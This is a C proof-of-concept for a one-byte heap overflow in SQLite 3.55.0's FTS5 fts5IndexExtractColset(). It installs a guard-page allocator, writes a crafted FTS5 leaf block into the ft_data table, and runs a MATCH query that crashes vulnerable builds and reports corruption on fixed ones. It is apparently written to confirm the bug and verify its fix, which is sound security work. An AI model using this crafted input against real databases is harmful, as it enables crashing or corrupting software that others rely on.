/*
 * FtsColsetOverrun -- SQLite 3.55.0 FTS5 fts5IndexExtractColset() heap buffer
 * overflow via a truncated column number in a position list.
 *
 * Root cause (ext/fts5/fts5_index.c, fts5IndexExtractColset()):
 *   After stopping at a 0x01 column marker, the decoder reads the first byte
 *   of the column number with:
 *       aCopy = p++;
 *       iCurrent = *p++;
 *       if( iCurrent & 0x80 ){ p--; p += fts5GetVarint32(p, iCurrent); }
 *   There is no check that p <= pEnd after the varint decode.  A crafted
 *   position list that ends exactly at the 0x01 marker makes the decoder read
 *   the following varint (up to 9 bytes) from past the end of the position
 *   list, then copy p-aCopy bytes into pIter->poslist.  The output buffer was
 *   sized nPos+FTS5_DATA_ZERO_PADDING (120+8 = 128 bytes here, which is the
 *   exact doubling capacity of Fts5Buffer), while the copy produces
 *   119 + 10 = 129 bytes: a one-byte heap-buffer-overflow write.
 *
 * Fix commit a15b130777d681d6c5c4667282cc16cc1190ae36 (2026-12-18, trunk,
 * UNRELEASED) adds:
 *       if( p>pEnd ){
 *         FTS5_CORRUPT_IDX(pIter->pIndex);
 *         return;
 *       }
 *
 * To make the one-byte overflow deterministic in a release build, this PoC
 * installs a SQLite memory allocator (public API sqlite3_config(
 * SQLITE_CONFIG_MALLOC)) that places each allocation at the end of a page
 * followed by a PROT_NONE guard page.  The vulnerable build writes one byte
 * past its 128-byte poslist buffer into the guard page -> SIGSEGV.
 * The fixed build detects the corrupt column number and returns
 * SQLITE_CORRUPT ("fts5: corruption in table \"ft\"").
 *
 * The crafted leaf is the 3.55.0-compatible variant of SQLite regression test
 * 11.0/11.1 in ext/fts5/test/fts5corruptC.test (bug 34 of the 2026-12-16
 * OSS-Scanner report, anthropic-20261216).
 */
#include "sqlite3.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <sys/mman.h>
#include <unistd.h>

/* ------------------------------------------------------------------ */
/* Guard-page SQLite allocator: every allocation ends at a page        */
/* boundary immediately followed by a PROT_NONE guard page.           */
/* ------------------------------------------------------------------ */
#define GP_MAGIC 0x47554152u
typedef struct {
  uint32_t magic;
  uint32_t pad;
  void *base;      /* start of mmap */
  size_t maplen;   /* total mapping length including guard page */
  size_t n;        /* requested (rounded) bytes */
} GpHdr;

static void *gp_malloc(int n){
  size_t sz = (size_t)((n + 7) & ~7);
  size_t need = sz + sizeof(GpHdr); /* header directly before returned pointer */
  long pg = sysconf(_SC_PAGESIZE);
  if( pg<=0 ) pg = 4096;
  size_t npages = (need + (size_t)pg - 1) / (size_t)pg;
  size_t datalen = npages * (size_t)pg;
  size_t maplen = datalen + (size_t)pg;
  unsigned char *base = (unsigned char*)mmap(0, maplen, PROT_READ|PROT_WRITE,
                                             MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
  if( base==MAP_FAILED ) return 0;
  /* Guard page at the end. */
  if( mprotect(base + datalen, (size_t)pg, PROT_NONE)!=0 ){
    munmap(base, maplen);
    return 0;
  }
  unsigned char *p = base + datalen - sz;   /* allocation ends at guard page */
  GpHdr *h = (GpHdr*)(p - sizeof(GpHdr));
  h->magic = GP_MAGIC;
  h->pad = 0;
  h->base = base;
  h->maplen = maplen;
  h->n = sz;
  return p;
}

static void gp_free(void *p){
  if( p==0 ) return;
  GpHdr *h = (GpHdr*)((unsigned char*)p - sizeof(GpHdr));
  if( h->magic!=GP_MAGIC ){
    fprintf(stderr, "gp_free: bad pointer %p\n", p);
    abort();
  }
  munmap(h->base, h->maplen);
}

static void *gp_realloc(void *p, int n){
  if( p==0 ) return gp_malloc(n);
  if( n==0 ){ gp_free(p); return 0; }
  GpHdr *h = (GpHdr*)((unsigned char*)p - sizeof(GpHdr));
  size_t old = h->n;
  void *q = gp_malloc(n);
  if( q==0 ) return 0;
  size_t nsz = (size_t)((n + 7) & ~7);
  memcpy(q, p, old < nsz ? old : nsz);
  gp_free(p);
  return q;
}

static int gp_size(void *p){
  if( p==0 ) return 0;
  GpHdr *h = (GpHdr*)((unsigned char*)p - sizeof(GpHdr));
  return (int)h->n;
}

static int gp_roundup(int n){ return (n + 7) & ~7; }
static int gp_init(void *x){ (void)x; return SQLITE_OK; }
static void gp_shutdown(void *x){ (void)x; }

static sqlite3_mem_methods gMethods = {
  gp_malloc, gp_free, gp_realloc, gp_size, gp_roundup, gp_init, gp_shutdown, 0
};

/* The crafted FTS5 leaf (140 bytes):
 *   00 00 00 8B           header: rowidOff=0, szLeaf=139
 *   02 30 61              term length=2, term bytes "0a" (query "^a")
 *   01                    rowid delta = 1
 *   81 70                 poslist size varint = 240 -> nPos=120
 *   [120 bytes]           poslist: 0x02, 118 x 0x03, final 0x01 column marker
 *   80*8 01               9-byte varint after the poslist, encoding column 1
 *   04                    page index at szLeaf: first term offset = 4
 */
static int build_leaf(unsigned char *blk){
  int n = 0;
  const int nPos = 120;
  blk[n++] = 0x00; blk[n++] = 0x00; blk[n++] = 0x00; blk[n++] = 0x8b;
  blk[n++] = 0x02; blk[n++] = 0x30; blk[n++] = 0x61;
  blk[n++] = 0x01;
  blk[n++] = 0x81; blk[n++] = 0x70;
  blk[n++] = 0x02;
  for(int i=1; i<nPos-1; i++) blk[n++] = 0x03;
  blk[n++] = 0x01;                    /* final column marker at poslist end */
  for(int i=0; i<8; i++) blk[n++] = 0x80;
  blk[n++] = 0x01;                    /* 9-byte varint -> value 1, p=pEnd+9 */
  blk[n++] = 0x04;                    /* page index: iTermOff = 4 */
  return n;
}

int main(int argc, char **argv){
  const char *path = argc>1 ? argv[1] : "ftscolset.db";
  remove(path);

  if( sqlite3_config(SQLITE_CONFIG_MALLOC, &gMethods)!=SQLITE_OK ){
    fprintf(stderr, "sqlite3_config MALLOC failed\n");
    return 2;
  }
  sqlite3 *db = 0;
  int rc = sqlite3_open(path, &db);
  if( rc!=SQLITE_OK ){
    fprintf(stderr, "open rc=%d\n", rc);
    return 2;
  }

  unsigned char blk[256];
  int nblk = build_leaf(blk);
  char hex[600];
  int h = 0;
  for(int i=0; i<nblk; i++) h += snprintf(hex+h, sizeof(hex)-h, "%02X", blk[i]);

  char sql[2048];
  snprintf(sql, sizeof(sql),
    "CREATE VIRTUAL TABLE ft USING fts5(c0, c1, c2);"
    "INSERT INTO ft(rowid, c0, c1, c2) "
    "  VALUES(1, trim(replace(printf('%%.64c', 'a'), 'a', 'a ')), 'b', 'c');"
    "UPDATE ft_data SET block = X'%s' WHERE id = 137438953473;", hex);
  char *err = 0;
  rc = sqlite3_exec(db, sql, 0, 0, &err);
  if( rc!=SQLITE_OK ){
    fprintf(stderr, "setup rc=%d err=%s\n", rc, err ? err : "");
    return 2;
  }
  sqlite3_close(db);

  rc = sqlite3_open(path, &db);
  if( rc!=SQLITE_OK ){
    fprintf(stderr, "reopen rc=%d\n", rc);
    return 2;
  }

  printf("[+] crafted 120-byte FTS5 poslist ending in 0x01 marker installed\n");
  printf("[*] running query: SELECT highlight(ft,0,'[',']') IS NULL "
         "FROM ft WHERE ft MATCH '{c0 c1}: ^a';\n");
  fflush(stdout);

  sqlite3_stmt *st = 0;
  rc = sqlite3_prepare_v2(db,
      "SELECT highlight(ft, 0, '[', ']') IS NULL "
      "FROM ft WHERE ft MATCH '{c0 c1}: ^a';", -1, &st, 0);
  if( rc!=SQLITE_OK ){
    printf("prepare rc=%d err=%s\n", rc, sqlite3_errmsg(db));
    fflush(stdout);
    return 1;
  }
  rc = sqlite3_step(st);
  if( rc==SQLITE_ROW ){
    printf("UNEXPECTED: query returned a row (no overflow caught)\n");
    fflush(stdout);
    return 1;
  }
  printf("step rc=%d err=%s\n", rc, sqlite3_errmsg(db));
  fflush(stdout);
  sqlite3_finalize(st);
  sqlite3_close(db);
  if( rc==SQLITE_CORRUPT ){
    printf("CORRUPTION-REPORTED-CLEANLY\n");
    return 0;
  }
  return 1;
}
